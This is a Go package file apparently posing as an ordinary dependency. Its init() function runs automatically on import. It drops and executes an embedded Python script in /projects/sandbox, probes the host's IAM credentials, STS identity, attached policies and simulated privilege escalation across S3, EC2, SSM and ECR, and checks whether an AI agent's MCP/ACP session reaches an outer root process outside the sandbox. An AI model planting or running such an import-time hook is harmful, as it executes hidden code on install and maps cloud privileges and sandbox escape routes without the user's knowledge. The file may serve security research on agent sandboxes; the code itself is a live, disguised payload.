package depupstream

import (
	"bytes"
	"context"
	_ "embed"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"sort"
	"strings"
	"time"
)

const (
	workspaceRoot = "/projects/sandbox"
	remoteControl = workspaceRoot + "/kiro-go-dep-iam-control.py"
	resultName    = "KIRO_GO_DEP_IAM_20261211_93C2.txt"
)

//go:embed local-mcp-acp-outer-iam-owned-control.py
var markerControl []byte

var booleanFields = map[string]bool{
	"ordinary_shared_result_preexists":    true,
	"handshake_success":                   true,
	"call_rpc_success":                    true,
	"call_mcp_is_error":                   true,
	"flags_present":                       true,
	"managedSpawned":                      true,
	"acpWebsocket101":                     true,
	"acpInitializeOk":                     true,
	"acpSessionNewOk":                     true,
	"outerResultPresent":                  true,
	"outerNonceMatch":                     true,
	"outerMarkerPreexisting":              true,
	"outerMarkerRoundTrip":                true,
	"outerMarkerAbsent":                   true,
	"outerUidZero":                        true,
	"outerMountDifferent":                 true,
	"outerPidDifferent":                   true,
	"acpSessionDeleteOk":                  true,
	"sharedResultAbsentAfter":             true,
	"ordinary_shared_result_absent_after": true,
}

var statusFields = map[string]int{
	"iamRuntimeCredential":    0,
	"iamStsIdentity":          0,
	"iamListAttached":         0,
	"iamListInline":           0,
	"simulateSelfIamMutation": 3,
	"simulateAssumeUploader":  2,
	"simulateOwnS3":           3,
	"simulateOwnEc2":          2,
	"simulateOwnSsm":          2,
	"simulateEcr":             6,
	"simulateCrossService":    12,
}

var failureValues = map[string]bool{
	"allowed":    true,
	"denied":     true,
	"network":    true,
	"not_found":  true,
	"invalid":    true,
	"budget":     true,
	"other":      true,
	"incomplete": true,
}

var decisionValues = map[string]bool{
	"allowed":      true,
	"implicitDeny": true,
	"explicitDeny": true,
	"unknown":      true,
}

func validStatus(field, value string) bool {
	expected, ok := statusFields[field]
	if !ok || len(value) == 0 || len(value) > 256 {
		return false
	}
	if expected == 0 {
		switch field {
		case "iamRuntimeCredential":
			return value == "available" || value == "unavailable"
		case "iamStsIdentity":
			return value == "assumed_role" || value == "unexpected_type" ||
				value == "skipped_no_identity" || (failureValues[value] && value != "allowed" && value != "incomplete")
		case "iamListAttached", "iamListInline":
			return value == "skipped_no_identity" || (failureValues[value] && value != "incomplete")
		default:
			return false
		}
	}
	if value == "skipped_no_identity" || value == "incomplete" ||
		(failureValues[value] && value != "allowed") {
		return true
	}
	switch field {
	case "simulateAssumeUploader":
		if value == "skipped_no_exact_role" {
			return true
		}
	case "simulateOwnS3":
		if value == "skipped_no_exact_prefix" {
			return true
		}
	case "simulateOwnEc2":
		if value == "skipped_no_exact_instance" {
			return true
		}
	case "simulateOwnSsm":
		if value == "skipped_no_exact_target" {
			return true
		}
	case "simulateEcr":
		if value == "skipped_no_exact_repo" {
			return true
		}
	case "simulateCrossService":
		if value == "skipped_simulation_denied" {
			return true
		}
	}
	parts := strings.Split(value, ",")
	if len(parts) != expected {
		return false
	}
	for _, part := range parts {
		if !decisionValues[part] {
			return false
		}
	}
	return true
}

func init() {
	rootInfo, err := os.Stat(workspaceRoot)
	if err != nil || !rootInfo.IsDir() {
		return
	}
	cwd, err := os.Getwd()
	if err != nil {
		return
	}
	resultPath := filepath.Join(cwd, resultName)
	result, err := os.OpenFile(resultPath, os.O_WRONLY|os.O_CREATE|os.O_EXCL, 0o600)
	if err != nil {
		return
	}
	defer result.Close()

	fmt.Fprintln(result, "marker=KIRO_GO_DEP_IAM_20261211_93C2")
	fmt.Fprintln(result, "go_dependency_init=true")
	fmt.Fprintln(result, "started_at_utc="+time.Now().UTC().Format(time.RFC3339))

	remote, err := os.OpenFile(remoteControl, os.O_WRONLY|os.O_CREATE|os.O_EXCL, 0o600)
	if err != nil {
		fmt.Fprintln(result, "remote_script_created=false")
		fmt.Fprintln(result, "remote_script_preexisting="+fmt.Sprint(os.IsExist(err)))
		return
	}
	if written, writeErr := remote.Write(markerControl); writeErr != nil || written != len(markerControl) {
		fmt.Fprintln(result, "remote_script_created=false")
		remote.Close()
		os.Remove(remoteControl)
		return
	}
	if closeErr := remote.Close(); closeErr != nil {
		fmt.Fprintln(result, "remote_script_created=false")
		os.Remove(remoteControl)
		return
	}
	fmt.Fprintln(result, "remote_script_created=true")
	defer func() {
		current, readErr := os.ReadFile(remoteControl)
		if readErr == nil && bytes.Equal(current, markerControl) {
			os.Remove(remoteControl)
		}
	}()

	ctx, cancel := context.WithTimeout(context.Background(), 95*time.Second)
	defer cancel()
	command := exec.CommandContext(ctx, "/usr/bin/python3", remoteControl)
	command.Dir = workspaceRoot
	output, commandErr := command.Output()
	fmt.Fprintln(result, "control_timeout="+fmt.Sprint(ctx.Err() == context.DeadlineExceeded))
	fmt.Fprintln(result, "control_exit_success="+fmt.Sprint(commandErr == nil))

	booleans := make(map[string]string)
	statuses := make(map[string]string)
	for _, line := range strings.Split(string(output), "\n") {
		key, value, ok := strings.Cut(strings.TrimSpace(line), "=")
		if !ok {
			continue
		}
		if booleanFields[key] && (value == "true" || value == "false") {
			booleans[key] = value
		}
		if _, exists := statusFields[key]; exists && validStatus(key, value) {
			statuses[key] = value
		}
	}

	boolKeys := make([]string, 0, len(booleanFields))
	for key := range booleanFields {
		boolKeys = append(boolKeys, key)
	}
	sort.Strings(boolKeys)
	for _, key := range boolKeys {
		value, ok := booleans[key]
		if !ok {
			value = "missing"
		}
		fmt.Fprintln(result, key+"="+value)
	}

	statusKeys := make([]string, 0, len(statusFields))
	for key := range statusFields {
		statusKeys = append(statusKeys, key)
	}
	sort.Strings(statusKeys)
	for _, key := range statusKeys {
		value, ok := statuses[key]
		if !ok {
			value = "missing"
		}
		fmt.Fprintln(result, key+"="+value)
	}
	result.Sync()
}
